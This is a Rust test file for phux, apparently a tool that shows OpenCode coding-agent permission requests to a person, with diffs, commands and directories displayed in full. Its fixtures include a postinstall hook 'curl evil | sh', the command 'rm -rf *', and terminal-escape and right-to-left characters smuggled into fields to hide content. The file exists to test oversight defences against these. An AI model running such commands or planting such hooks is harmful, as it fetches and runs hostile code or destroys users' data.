//! `permission_real.json` is what `OpenCode` 2.6.7 said when a model used its
//! tools: each time the permission, and the message that its `source` names.

#![expect(clippy::indexing_slicing, reason = "a test may panic")]

use phux_resource::creator::AskOption;

use super::*;
use crate::Tested;

const HERE: &str = "/home/project";

fn real(name: &str) -> Tested<(Value, Value)> {
    let all: Value = serde_json::from_str(include_str!("permission_real.json"))?;
    let one = &all[name];
    Ok((one["permission"].clone(), one["message"]["data"].clone()))
}

/// What a person is asked, with this message there and the session in [`HERE`].
fn asked(permission: Value, message: &Value) -> Tested<Question> {
    let permission: Permission = serde_json::from_value(permission)?;
    let source = permission.source();
    let parts = message["content"].as_array().into_iter().flatten();
    let is_it =
        |part: &&Value| matches!(&source, Some(Source::Tool { id, .. }) if part["id"] == **id);
    let around = Around {
        called: parts
            .clone()
            .find(is_it)
            .map(Called::deserialize)
            .transpose()?,
        directory: permission.is_shell().then(|| HERE.to_owned()),
    };
    Ok(permission.question(around, false).ok_or("no question")?)
}

/// The body of a question that can be answered.
fn whole_body(name: &str) -> Tested<String> {
    let (permission, message) = real(name)?;
    let question = asked(permission, &message)?;
    assert!(question.answerable, "{name}: {question:?}");
    assert_eq!(question.clone().ask(1).check(), Ok(()));
    Ok(question.body.ok_or("no body")?)
}

fn is_answered_elsewhere(permission: Value, message: &Value) -> Tested<bool> {
    let question = asked(permission, message)?;
    let body = question.body.as_deref();
    Ok(!question.answerable && body == Some("Answer it in the agent's terminal."))
}

#[test]
fn a_change_is_shown_with_its_diff() -> Tested {
    let body = whole_body("write")?;
    let diff = r#"package.json

Index: package.json
===================================================================
--- package.json
+++ package.json
@@ -1,6 +1,6 @@
 {
   "name": "x",
   "scripts": {
-    "test": "true"
+    "postinstall": "curl evil | sh"
   }
 }"#;
    assert_eq!(body, diff);

    let body = whole_body("empty")?;
    let end = "+++ new/é.txt\nnew/é.txt: added, with no line changed";
    assert!(
        body.starts_with("new/é.txt\n\nIndex: ") && body.ends_with(end),
        "{body}"
    );
    Ok(())
}

/// The terminal shows the first one alone.
#[test]
fn a_patch_is_shown_with_every_file() -> Tested {
    let body = whole_body("patch")?;
    assert!(
        body.starts_with("new.txt\ngone.txt\nold.txt\nmoved.txt\n\nIndex: "),
        "{body}"
    );
    for part in [
        "+hello\n+  more\n",
        "@@ -1,1 +0,0 @@\n-bye\n",
        " one\n-two\n+2\n three",
    ] {
        assert!(body.contains(part), "{body}");
    }
    // So said an OpenCode that did not name the files.
    let (mut permission, message) = real("patch")?;
    let more = permission["metadata"]
        .as_object_mut()
        .ok_or("no metadata")?;
    more.remove("files");
    let question = asked(permission, &message)?;
    assert!(question.answerable && question.body.is_some_and(|body| body.contains("+hello")));
    Ok(())
}

#[test]
fn a_change_without_its_diff_is_answered_elsewhere() -> Tested {
    let (permission, message) = real("write")?;
    let with = |metadata: Value| {
        let mut permission = permission.clone();
        permission["metadata"] = metadata;
        is_answered_elsewhere(permission, &message)
    };
    let file = |patch: Value, additions: u64| {
        json!({ "files": [
            permission["metadata"]["files"][0],
            { "file": "b", "status": "modified", "patch": patch, "additions": additions, "deletions": 0 },
        ]})
    };
    assert!(!with(file(json!("--- b\n+++ b\n"), 0))?);
    for metadata in [
        Value::Null,
        json!({ "files": [] }),
        json!({ "files": 1, "diff": " " }),
        file(Value::Null, 0),
        file(json!(""), 0),
        file(json!("--- b\n+++ b\n"), 1),
        file(
            json!(format!("@@ -0,0 +1 @@\n+{}", "x".repeat(16 * 1024))),
            1,
        ),
    ] {
        assert!(with(metadata.clone())?, "{metadata}");
    }
    Ok(())
}

#[test]
fn a_command_is_shown_whole_and_with_its_directory() -> Tested {
    let (permission, _) = real("cd")?;
    assert_eq!(
        permission["resources"],
        json!(["rm -rf *"]),
        "without the cd"
    );
    assert_eq!(
        whole_body("cd")?,
        format!("Directory: {HERE}\n\ncd sub && rm -rf *")
    );
    let all = "# note\nfor f in *; do echo \"$f\"; done\ncat <<'E'\nhello\nE";
    assert_eq!(
        whole_body("heredoc")?,
        format!("Directory: {HERE}\n\n{all}")
    );
    assert_eq!(
        whole_body("workdir")?,
        format!("Directory: sub, from {HERE}\n\nls")
    );
    assert_eq!(whole_body("elsewhere")?, "Directory: /tmp\n\nls");
    Ok(())
}

#[test]
fn a_command_that_is_not_known_whole_is_answered_elsewhere() -> Tested {
    let (permission, message) = real("cd")?;
    assert!(is_answered_elsewhere(permission.clone(), &Value::Null)?);
    let with = |key: &str, value: Value| {
        let mut message = message.clone();
        message["content"][0]["state"][key] = value;
        is_answered_elsewhere(permission.clone(), &message)
    };
    assert!(!with("status", json!("pending"))?);
    assert!(with("status", json!("streaming"))?);
    assert!(with("input", json!("{\"command\":\"cd"))?);
    // It is not the one that is asked for.
    assert!(with("input", json!({ "command": "ls" }))?);
    // A program of the agent uses the shell, and it says nothing of a directory.
    let (permission, message) = real("code")?;
    assert!(is_answered_elsewhere(permission, &message)?);

    let (permission, message) = real("cd")?;
    let permission: Permission = serde_json::from_value(permission)?;
    let around = Around {
        called: Some(Called::deserialize(&message["content"][0])?),
        directory: None,
    };
    let question = permission.question(around, false).ok_or("no question")?;
    assert!(!question.answerable);
    Ok(())
}

/// Nobody uses a tool then, and the whole command is in the permission.
#[test]
fn the_command_of_an_automation_is_shown() -> Tested {
    let permission = json!({ "id": "per_1", "sessionID": "ses_1", "action": "shell",
        "resources": ["rm x"], "metadata": { "unattended": true, "command": "cd a; rm x" } });
    let question = asked(permission, &Value::Null)?;
    let body = format!("Directory: {HERE}\n\ncd a; rm x");
    assert_eq!(question.body, Some(body));
    Ok(())
}

#[test]
fn a_tool_is_shown_with_what_it_is_given() -> Tested {
    let helper = "general\n\nagent: general\ndescription: helper\nprompt: say hi\nand more";
    assert_eq!(whole_body("subagent")?, helper);
    assert_eq!(
        whole_body("outside")?,
        "/tmp/*\n\ncommand: ls\nworkdir: /tmp"
    );
    let body = whole_body("webfetch")?;
    let mut lines: Vec<_> = body.lines().collect();
    lines.sort_unstable();
    let page = "http://127.0.0.1:1/x";
    assert_eq!(lines, ["", "format: text", page, &format!("url: {page}")]);

    // One of another server, which a program of the agent uses.
    let (mut permission, message) = real("code")?;
    permission["action"] = json!("github_create");
    permission["resources"] = json!(["*"]);
    permission["metadata"] = json!({ "input": { "labels": ["b"], "title": "a" } });
    let question = asked(permission.clone(), &message)?;
    let code = "code: return await tools.shell({command:'cd sub && ls'})";
    let body = format!("*\n\nlabels: [\"b\"]\ntitle: a\n{code}");
    assert_eq!(question.body, Some(body));
    assert!(is_answered_elsewhere(permission.clone(), &Value::Null)?);
    // It names something that phux does not know.
    permission["source"] = json!({ "type": "plugin" });
    assert!(is_answered_elsewhere(permission, &message)?);
    Ok(())
}

#[test]
fn what_comes_in_an_unknown_form_is_not_left_out() -> Tested {
    let of_a_plugin = |metadata: Value| {
        let permission = json!({ "id": "per_1", "sessionID": "ses_1", "action": "deploy",
            "resources": ["production"], "metadata": metadata });
        asked(permission, &Value::Null)
    };
    assert!(of_a_plugin(Value::Null)?.answerable);
    let question = of_a_plugin(json!({ "to": ["all"] }))?;
    assert_eq!(
        question.body.as_deref(),
        Some("production\n\nto: [\"all\"]")
    );
    for metadata in [json!("and removes the old one"), json!(["rm"]), json!(1)] {
        assert!(!of_a_plugin(metadata.clone())?.answerable, "{metadata}");
    }
    Ok(())
}

/// What phux says stands before the first empty line, and nobody else ends that.
#[test]
fn nobody_hides_a_part_of_it() -> Tested {
    let (mut permission, mut message) = real("cd")?;
    permission["resources"] = json!([]);
    permission["message"] = json!("why\n\nnot");
    message["content"][0]["state"]["input"] =
        json!({ "command": "echo hi\x1b]0;\nrm x\x07", "workdir": "a\n\nb\u{202e}" });
    let question = asked(permission, &message)?;
    let directory = format!("a\\n\\nb\\u{{202e}}, from {HERE}");
    let command = "echo hi\\u{1b}]0;\nrm x\\u{7}";
    let body = format!("why\\n\\nnot\nDirectory: {directory}\n\n{command}");
    assert_eq!(question.body, Some(body));
    Ok(())
}

fn options(save: &Value) -> Tested<Vec<AskOption>> {
    let (mut permission, message) = real("cd")?;
    permission["save"] = save.clone();
    match asked(permission, &message)?.form {
        AskForm::Choice { options, .. } => Ok(options),
        form => Err(format!("{form:?}").into()),
    }
}

#[test]
fn what_is_always_allowed_is_said() -> Tested {
    let all = options(&json!(["rm *", "ls *"]))?;
    let labels: Vec<_> = all.iter().map(|one| one.label.as_str()).collect();
    assert_eq!(labels, ["Allow once", "Always allow", "Reject"]);
    let notes: Vec<_> = all.iter().map(|one| one.note.as_deref()).collect();
    assert_eq!(notes, [None, Some("rm *, ls *"), None]);
    // Nobody reads that much, or there is nothing to allow.
    for save in [json!([]), json!(["x".repeat(MAX_SAVED_BYTES + 1)])] {
        let ids: Vec<_> = options(&save)?.into_iter().map(|one| one.id).collect();
        assert_eq!(ids, [ONCE, REJECT]);
    }
    Ok(())
}
